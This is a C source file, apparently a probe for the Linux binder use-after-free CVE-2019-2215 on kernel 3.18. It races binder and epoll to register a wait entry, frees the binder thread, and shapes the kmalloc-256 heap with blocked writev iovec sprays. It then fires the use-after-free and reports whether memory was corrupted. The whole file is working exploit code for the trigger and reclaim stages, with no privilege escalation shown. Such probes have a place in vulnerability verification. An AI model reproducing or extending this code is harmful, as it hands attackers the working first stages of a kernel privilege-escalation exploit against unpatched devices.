/*
 * probe318d.c - CVE-2019-2215 probe for Linux 3.18.107 binder.
 *
 * Same verified trigger as probe318c, plus two-phase kmalloc-256 heap
 * shaping: PRE blocked writevs drain the per-CPU freelist before
 * BINDER_THREAD_EXIT, POST blocked writevs (32 iovecs each, same cache
 * as the 0xfc-byte binder_thread) allocate right after the free so the
 * freed slot is likely taken. epoll_ctl(DEL) list_dels the wait entry
 * whose head sits inside that iovec array -> owning writev returns EFAULT.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/epoll.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/uio.h>
#include <unistd.h>

struct binder_write_read {
    uint32_t write_size;
    uint32_t write_consumed;
    uint32_t write_buffer;
    uint32_t read_size;
    uint32_t read_consumed;
    uint32_t read_buffer;
};

struct binder_transaction_data {
    union { uint32_t handle; uint32_t ptr; } target;
    uint32_t cookie;
    uint32_t code;
    uint32_t flags;
    int32_t sender_pid;
    uint32_t sender_euid;
    uint32_t data_size;
    uint32_t offsets_size;
    union {
        struct { uint32_t buffer; uint32_t offsets; } ptr;
        uint8_t buf[8];
    } data;
};

#define BINDER_WRITE_READ _IOWR('b', 1, struct binder_write_read)
#define BINDER_THREAD_EXIT _IOW('b', 8, int32_t)
#define BC_TRANSACTION _IOW('c', 0, struct binder_transaction_data)
#define BR_NOOP _IO('r', 12)
#define BR_TRANSACTION_COMPLETE _IO('r', 6)

#define IOV_N 32
#define MAX_SPRAY 128

static uint8_t *g_page;
static int g_fd = -1;
static int g_epfd = -1;
static int g_pre = 48;
static int g_post = 48;
static int g_total = 0;
static int g_pipes[MAX_SPRAY][2];
static struct iovec g_iovs[MAX_SPRAY][IOV_N];
static volatile int g_phase = 0;
static volatile int g_ready[MAX_SPRAY];
static volatile ssize_t g_ret[MAX_SPRAY];
static volatile int g_err[MAX_SPRAY];

static void pin_cpu(int cpu) {
    cpu_set_t s;
    CPU_ZERO(&s);
    CPU_SET(cpu, &s);
    sched_setaffinity(0, sizeof(s), &s);
}

static int verify_pending(int fd) {
    int fl = fcntl(fd, F_GETFL, 0);
    fcntl(fd, F_SETFL, fl | O_NONBLOCK);
    uint8_t rbuf[4096];
    struct binder_write_read bwr;
    memset(&bwr, 0, sizeof(bwr));
    bwr.read_size = sizeof(rbuf);
    bwr.read_buffer = (uint32_t)(uintptr_t)rbuf;
    errno = 0;
    int rr = ioctl(fd, BINDER_WRITE_READ, &bwr);
    int e = errno;
    if (rr < 0 && e == EAGAIN) return 1;
    return 0;
}

static int send_pending_txn(int fd) {
    uint8_t wbuf[4 + sizeof(struct binder_transaction_data)];
    memset(wbuf, 0, sizeof(wbuf));
    uint32_t cmd = BC_TRANSACTION;
    memcpy(wbuf, &cmd, 4);
    struct binder_transaction_data *tr = (void *)(wbuf + 4);
    tr->target.handle = 0;
    tr->code = 0;
    tr->flags = 0;

    uint8_t rbuf[1024];
    memset(rbuf, 0, sizeof(rbuf));

    struct binder_write_read bwr;
    memset(&bwr, 0, sizeof(bwr));
    bwr.write_size = sizeof(wbuf);
    bwr.write_buffer = (uint32_t)(uintptr_t)wbuf;
    bwr.read_size = sizeof(rbuf);
    bwr.read_buffer = (uint32_t)(uintptr_t)rbuf;

    errno = 0;
    int r = ioctl(fd, BINDER_WRITE_READ, &bwr);
    if (r < 0) return -1;
    uint32_t c0 = 0, c1 = 0;
    if (bwr.read_consumed >= 4) memcpy(&c0, rbuf, 4);
    if (bwr.read_consumed >= 8) memcpy(&c1, rbuf + 4, 4);
    return (bwr.read_consumed == 8 && c0 == BR_NOOP &&
            c1 == BR_TRANSACTION_COMPLETE) ? 0 : -1;
}

static void *spray_thread(void *arg) {
    int t = (int)(intptr_t)arg;
    int phase = (t < g_pre) ? 1 : 2;
    g_ready[t] = 1;
    while (g_phase < phase) sched_yield();
    errno = 0;
    ssize_t r = writev(g_pipes[t][1], g_iovs[t], IOV_N);
    g_err[t] = errno;
    g_ret[t] = r;
    return NULL;
}

int main(int argc, char **argv) {
    setbuf(stdout, NULL);
    pin_cpu(0);
    if (argc > 2) {
        int a = atoi(argv[1]), b = atoi(argv[2]);
        if (a > 0 && b > 0 && a + b <= MAX_SPRAY) { g_pre = a; g_post = b; }
    }
    g_total = g_pre + g_post;

    g_page = mmap((void *)0x20000000, 4096, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (g_page == MAP_FAILED) { printf("mmap errno=%d\n", errno); return 1; }
    memset(g_page, 0x41, 4096);

    printf("[*] probe318d start uid=%d pre=%d post=%d\n",
           getuid(), g_pre, g_post);

    int won = 0;
    for (int attempt = 1; attempt <= 300 && !won; attempt++) {
        g_fd = open("/dev/binder", O_RDONLY);
        if (g_fd < 0) { printf("open binder errno=%d\n", errno); return 1; }
        g_epfd = epoll_create(1000);
        if (g_epfd < 0) { printf("epoll_create errno=%d\n", errno); return 1; }

        if (send_pending_txn(g_fd) != 0) {
            close(g_epfd); close(g_fd); usleep(1000); continue;
        }
        struct epoll_event ev;
        memset(&ev, 0, sizeof(ev));
        ev.events = EPOLLIN;
        ev.data.fd = g_fd;
        if (epoll_ctl(g_epfd, EPOLL_CTL_ADD, g_fd, &ev) != 0) {
            close(g_epfd); close(g_fd); continue;
        }
        struct epoll_event out;
        int n = epoll_wait(g_epfd, &out, 1, 0);
        if (n == 0 && verify_pending(g_fd)) {
            printf("[+] attempt %d: verified thread->wait registered\n", attempt);
            won = 1;
            break;
        }
        close(g_epfd); close(g_fd);
        usleep(500);
    }
    if (!won) { printf("[-] could not win the race\n"); return 2; }

    for (int t = 0; t < g_total; t++) {
        for (int i = 0; i < IOV_N; i++) {
            g_iovs[t][i].iov_base = g_page;
            g_iovs[t][i].iov_len = 1;
        }
        g_iovs[t][5].iov_base = NULL;
        g_iovs[t][5].iov_len = 0;   /* wait.lock = 0 */
        g_iovs[t][6].iov_base = g_page;
        g_iovs[t][6].iov_len = 1;

        if (pipe(g_pipes[t]) != 0) { printf("pipe errno=%d\n", errno); return 1; }
        int fl = fcntl(g_pipes[t][1], F_GETFL, 0);
        fcntl(g_pipes[t][1], F_SETFL, fl | O_NONBLOCK);
        char fill[4096];
        memset(fill, 0x42, sizeof(fill));
        for (;;) {
            ssize_t w = write(g_pipes[t][1], fill, sizeof(fill));
            if (w <= 0) break;
        }
        fcntl(g_pipes[t][1], F_SETFL, fl & ~O_NONBLOCK);
    }

    pthread_t th[MAX_SPRAY];
    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_setstacksize(&attr, 128 * 1024);
    for (int t = 0; t < g_total; t++)
        pthread_create(&th[t], &attr, spray_thread, (void *)(intptr_t)t);

    while (1) {
        int all = 1;
        for (int t = 0; t < g_total; t++) if (!g_ready[t]) all = 0;
        if (all) break;
        usleep(1000);
    }

    /* Phase 1: pre-spray drains kmalloc-256 freelist. */
    __atomic_store_n(&g_phase, 1, __ATOMIC_SEQ_CST);
    usleep(400000);

    int r = ioctl(g_fd, BINDER_THREAD_EXIT, NULL);
    /* Phase 2: post-spray allocates right after the free. */
    __atomic_store_n(&g_phase, 2, __ATOMIC_SEQ_CST);
    usleep(300000);

    struct epoll_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.events = EPOLLIN;
    ev.data.fd = g_fd;
    errno = 0;
    int dr = epoll_ctl(g_epfd, EPOLL_CTL_DEL, g_fd, &ev);
    int derr = errno;
    printf("[*] THREAD_EXIT=%d epoll DEL=%d errno=%d\n", r, dr, derr);

    usleep(50000);
    char buf[4096];
    for (int t = 0; t < g_total; t++)
        read(g_pipes[t][0], buf, sizeof(buf));

    for (int t = 0; t < g_total; t++)
        pthread_join(th[t], NULL);

    int corrupt = 0;
    for (int t = 0; t < g_total; t++) {
        if (g_ret[t] != 31) {
            printf("[!] spray[%d] writev=%zd errno=%d (expected 31) -> CORRUPTED\n",
                   t, g_ret[t], g_err[t]);
            corrupt++;
        }
    }
    printf("[*] verdict: %s (%d/%d corrupted)\n",
           corrupt ? "UAF FIRED" : "no corruption (patched or reclaim miss)",
           corrupt, g_total);
    return 0;
}
